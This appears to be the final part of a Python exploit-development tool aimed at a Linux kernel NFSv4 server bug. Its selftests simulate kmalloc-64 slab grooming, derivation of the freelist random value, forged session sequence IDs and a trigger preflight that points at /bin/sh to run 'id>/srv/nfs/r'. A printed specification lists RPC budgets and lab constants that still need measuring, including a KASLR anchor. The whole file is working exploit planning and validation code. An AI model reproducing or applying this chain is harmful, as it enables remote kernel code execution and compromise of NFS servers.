    s.ck(not keeper_due(100, 110), "no keepalive 10 s after a renew")
    s.ck(keeper_due(100, 100 + KEEPALIVE_S), "keepalive at the period")
    sch = {"carrier": dict(kind="carrier"), "open": dict(kind="open"),
           "v": dict(kind="victim"), "veh": dict(kind="vehicle", forged=True,
                                                destroyed=True),
           "x": dict(kind="x")}
    acts = plan_teardown(sch, armed=[dict(name="v", writer_slot=7,
                                          writer_seqid=3,
                                          t_slot=41, holds_group_info=True)],
                         x=dict(freed=True))
    ops = [(a["op"], a["sessions"]) for a in acts]
    s.eq(ops[0], ("disarm", "v"), "teardown disarms the armed successor first")
    by = {name: op for op, name in ops}
    s.eq(by.get("x"), "park", "a freed A means X must be parked")
    s.eq(by.get("carrier"), "keep", "the carrier is never destroyed")
    s.eq(by.get("open"), "keep", "the OPEN session is never destroyed")
    s.eq(by.get("veh"), "keep", "an already-destroyed vehicle is left alone")
    acts = plan_teardown(sch, x=dict(freed=False))
    by = {name: a["op"] for a in acts for name in [a["sessions"]]}
    s.eq(by["x"], "close", "an intact conn may be closed")
    s.eq(park_plan([3, 4], "test")["op"], "park", "park_plan")

    print("[9c] L1/L4 helpers")
    body = bytearray(120)
    body[25:29] = (0x00532700).to_bytes(4, "little")
    s.eq(arm_forged_seqid(bytes(body)), 0x00532700,
         "the arm's forged sl_seqid is computed from its own reply")
    s.ck(probe_hit(E_FALSE_RETRY) and not probe_hit(E_MISORDERED),
         "probe_hit: 10076 marked, 10063 clean")
    s.ck(arm_ok_status(0) and arm_ok_status(E_CONN_NOT_BOUND) and
         not arm_ok_status(E_MISORDERED), "arm_ok_status")
    pre = trigger_preflight(na, ns, nt, T, XP_A, 0xFFFFFFFF8109CDC0,
                            b"id>/srv/nfs/r", 0xFFFFFFFF810753D1)
    bad = [n for n, ok in pre if not ok]
    s.eq(bad, [], "trigger_preflight passes on the three layouts")
    s.ck(len(pre) >= 18, "preflight covers every field the close reads")
    s.eq([n for n, ok in trigger_preflight(na, ns, nt, T, XP_A,
                                           0xFFFFFFFF8109CDC0,
                                           b"id>/srv/nfs/r",
                                           0xFFFFFFFF81000000) if not ok][0],
         "S.path == /bin/sh", "a wrong /bin/sh pointer is caught")

    print("[10] RPC budget")
    b = budget()
    s.ck(b["total_worst"] > b["total_typical"], "worst > typical")
    s.eq(COST["leak"], 1, "one replay per observation")
    s.ck(b["step3_opens"] <= 3 + 2 * K_MAX, "step-3 OPEN+leak bound")

    print("\n%d checks, %d failed" % (s.n, len(s.bad)))
    for x in s.bad:
        print("  - %s" % x)
    return 0 if not s.bad else 1


def _reclaim_scenario(s, K, magic, arm):
    """Drive ReclaimSM against a simulated allocator whose *active* page still
    has K free chunks ahead of ours (the measured 8..126)."""
    w = _world()
    k64 = w["k64"]
    ctx = Ctx(magic=magic)
    win = PageModel(w["blob"], ctx, arm=arm)
    if not win.ok:
        return s.ck(False, "K=%d: no base vote" % K)
    runs = win.run_of(3, "ours_gi")
    if not runs:
        return s.ck(False, "K=%d: no 3-run" % K)
    A, S, T = [win.chunks[c].addr for c in runs[-1]]
    xp, ses = 0xFFFF888100800000, 0xFFFF888100A00000
    ctx.ours_xp = [xp]
    ac = (A - k64.base) // KM64
    k64.alloc_to(ac, make_conn(A, xp, ses, CB_LOST))
    win = _reblob(w, k64, ctx, arm)
    if win.chunk_of(A).kind != "conn_ours":
        return s.ck(False, "K=%d: A does not read back as our conn" % K)
    for x in (T, S, A):                       # step-3 free order
        k64.kfree((x - k64.base) // KM64)
    win = _reblob(w, k64, ctx, arm)
    rnd, deriv = derive_random(win, [A, S, T])
    if rnd != k64.rnd:
        return s.ck(False, "K=%d: s->random not recovered" % K)
    want = {"A": name_A(dict(pers=ses + SE_CONNS_OFF,
                             persp=ses + SE_CONNS_OFF), xp, ses,
                        0xFFFFFFFF8109CDC0, 1),
            "S": name_S(T, 0xFFFFFFFF810753D1, 7),
            "T": name_T(T, 0xFFFFFFFF810753D1, b"id>/srv/nfs/r", tag=3)}
    for k, v in want.items():
        ctx.names[v] = k
    sm = ReclaimSM({"A": A, "S": S, "T": T}, want, None, ctx)
    state = dict(sent=0, other=FakeK64(0xFFFF888200000000, 0xABCDEF))

    def one_open(kind):
        if state["sent"] < K:                 # the active page is somebody else's
            if state["other"].pop() is None:
                state["other"] = FakeK64(0xFFFF888300000000 +
                                         0x10000 * state["sent"], 0x1357)
                state["other"].pop()
            state["sent"] += 1
            return True
        c = k64.pop()
        if c is None:
            return False
        k64.alloc_to(c, want[kind])
        state["sent"] += 1
        return True

    for _ in range(400):
        act = sm.next_action(win)
        op = act["op"]
        if op == "verify":
            break
        if op == "abort":
            print("      K=%d abort at %s: %s" % (K, act.get("key"), act["why"]))
            return False
        key = act.get("key")
        if op == "done":
            sm.apply(key, act)
            continue
        if op == "open":
            if not one_open(key):
                return s.ck(False, "K=%d: allocator dry" % K)
            sm.apply(key, act)
        elif op in ("free_gi", "free_conn_inline"):
            ch = win.chunk_of(act["addr"])
            c = (act["addr"] - k64.base) // KM64
            if op == "free_gi" and (ch is None or ch.kind != "ours_gi"):
                print("      K=%d: refusing to free %s (%s)"
                      % (K, a64(act["addr"]), ch and ch.kind))
                return False
            if k64.is_free(c):
                print("      K=%d: double free of %s" % (K, a64(act["addr"])))
                return False
            k64.kfree(c)
            sm.apply(key, act)
            one_open(key)
        else:
            print("      K=%d unhandled %r" % (K, act))
            return False
        win = _reblob(w, k64, ctx, arm)
        for k2 in ("A", "S", "T"):
            if not sm.done[k2] and sm.decide(win, k2)["op"] == "done":
                sm.apply(k2, dict(op="done", key=k2))
    if not all(sm.done.values()):
        print("      K=%d did not converge: %r" % (K, sm.done))
        return False
    for k2, x in (("A", A), ("S", S), ("T", T)):
        ch = win.chunk_of(x)
        if ch is None or ch.kind != "name_live":
            print("      K=%d: %s ends as %s" % (K, a64(x), ch and ch.kind))
            return False
    return True


def print_spec():
    b = budget()
    print(SPEC.strip())
    print("\nRPC BUDGET (computed from COST: %s)" % COST)
    for k in ("boot", "victim_create", "victim_prime", "discovery_marks",
              "discovery_probes", "discovery_repair", "arm_candidates",
              "arm_disarm", "anchor", "landing", "step3_free", "step3_opens",
              "step3_repair", "step3_verify", "lease_keepalives"):
        print("  %-20s %6d" % (k, b[k]))
    print("  %-20s %6d" % ("TOTAL typical", b["total_typical"]))
    print("  %-20s %6d" % ("TOTAL worst", b["total_worst"]))
    print("""
STEP-3 BUDGET PER POSITION (each OPEN and each leak costs 1 RPC)
  A: <= %d OPENs while waiting for the page to become active (K <= %d),
     each followed by 1 leak; <= %d repairs, each 1 vehicle + 1 OPEN + 1 leak
  S: <= %d OPENs / %d repairs      T: <= %d OPENs / %d repairs
  refuse, never repair, when the position holds a live conn, a shared
  group_info, a foreign object, or a partially visible chunk (c = 62)
""" % (MAX_OPEN_A, K_MAX, MAX_REPAIR, MAX_OPEN_ST, MAX_REPAIR,
       MAX_OPEN_ST, MAX_REPAIR))
    print("""
CONSTANTS THAT STILL NEED LAB MEASUREMENT ([M])
 1  The 0xF60 signature: with t at 0xF60 no slot record is visible (the
    window starts at t+0x47, the last object ends at 0xFC0). Confirm from
    inst1-perm-tables.txt that the index->offset map is a fresh random
    permutation per slab page -- i.e. the 0xF60 slot must be *found by
    leaking armed candidates*, never by index.
 2  P(conn lands in WP) per CREATE_SESSION socket, and P(at G) after
    kfree(G). chain_fable measured '1 socket' with kcore in the loop; blind
    it is the rate that sets MAX_SOCKETS and MAX_LAND.
 3  nx - xp: 0x1e0 measured, header math says 0x1d8 (SPEC2 8.2).
 4  The module text window MODLO..MODHI (0xffffffffc0000000..d0000000 here).
 5  That s->random derived from two consecutive frees still decodes after
    the page moves between the per-CPU freelist and the partial list.
 6  Whether a core-text pointer (KASLR ANCHOR) ever appears in this window:
    SPEC2 8.1 says no. This is gate G0, and without it the page can be built
    but not triggered.
 7  That svc_delete_xprt leaves u.list self-linked (nx == pr == &u) before
    kfree, and that kfree only writes +0x20: one kcore diff of a closed
    single-conn socket. Drives the bootstrap anchor (V4).
 8  Co-residency of two conns of one session in one kmalloc-64 page (the V2
    couple): P per BIND_CONN_TO_SESSION, and whether MAX_BIND = 4 suffices.
    Without the couple every leak after step 3 loses its base.
 9  K, the OPEN index that first reaches WP: 3..10 measured in chain_fable
    (0 repairs) and 46/240 in inst2-reclaim; 8..126 is the planning bound.
10  That an OPEN with a 2-byte machine name and 0 supplementary gids
    performs exactly one kmalloc-64 allocation (the owner name) --
    per-request cache trace on the lab.
11  Whether a replayed SEQUENCE (seqid == sl_seqid) renews the client lease.
    If it does not, the carrier keepalive is mandatory every <= 30 s.
12  Whether a *freed* 14-gid group_info really keeps gids[0..5] and
    gids[8..13] intact (only +0x20 is written by kfree): that is what makes
    'gi_dead' a positive identification.
""")


def parse_file(path, t_off=None, base=None):
    blob = open(path, "rb").read()
    ctx = Ctx()
    arm = dict(t_off=t_off) if t_off is not None else {}
    win = PageModel(blob, ctx, arm=arm)
    print("t_off      : %s" % (None if win.t_off is None else hex(win.t_off)))
    print("B          : %s" % win.B)
    print("records    : %s" % [(r["idx"], hex(r["o"])) for r in win.recs])
    print("base       : %s" % a64(win.base))
    print("votes      : %s" % [(s, a64(b), w) for s, b, w in
                               (win.votes or [])][:6])
    print("rejects    : %s" % (win.rejects[:6],))
    if win.base is not None:
        for c, ch in sorted(win.chunks.items()):
            print("  c%-2d %#010x %-16s %s" % (c, ch.addr, ch.kind,
                                               (ch.info or "")))
    return 0 if win.ok else 1


def main(argv=None):
    ap = argparse.ArgumentParser(description="leak-only page build (offline)")
    ap.add_argument("--selftest", action="store_true")
    ap.add_argument("--spec", action="store_true")
    ap.add_argument("--parse", metavar="BLOB")
    ap.add_argument("--t-off", type=lambda x: int(x, 0))
    ap.add_argument("--base", type=lambda x: int(x, 0))
    a = ap.parse_args(argv)
    if a.selftest:
        return selftest()
    if a.spec:
        print_spec()
        return 0
    if a.parse:
        return parse_file(a.parse, a.t_off, a.base)
    print(__doc__.strip())
    return 2


if __name__ == "__main__":
    sys.exit(main())
